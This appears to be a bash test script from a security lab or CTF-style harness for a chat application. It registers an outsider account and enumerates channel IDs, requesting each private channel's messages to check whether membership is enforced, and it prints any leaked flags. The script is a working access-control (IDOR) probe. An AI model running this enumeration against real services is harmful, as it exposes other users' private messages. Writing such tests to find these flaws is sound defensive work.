#!/usr/bin/env bash
# ONE attack: can an outsider read a private channel's messages?
#
# The attacker is NOT a member of the victim's private channel. We register a
# fresh account, then ask each channel for its message list. If the app forgets
# to check membership, the secret message comes straight back.
#
# We don't know the channel id, so we try a small range (ids 1..N). A real
# attack would discover ids instead of hardcoding one -- that is the point.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh

t=$(outsider)                        # fresh attacker token, member of nothing
for id in $(seq 1 "$N"); do
  curl -s --max-time 3 "$APP_URL/api/channels/$id/messages" \
       -H "Authorization: Bearer $t"
  echo                               # newline so bodies don't fuse together
done | flags                         # print any FLAG_ the server leaked
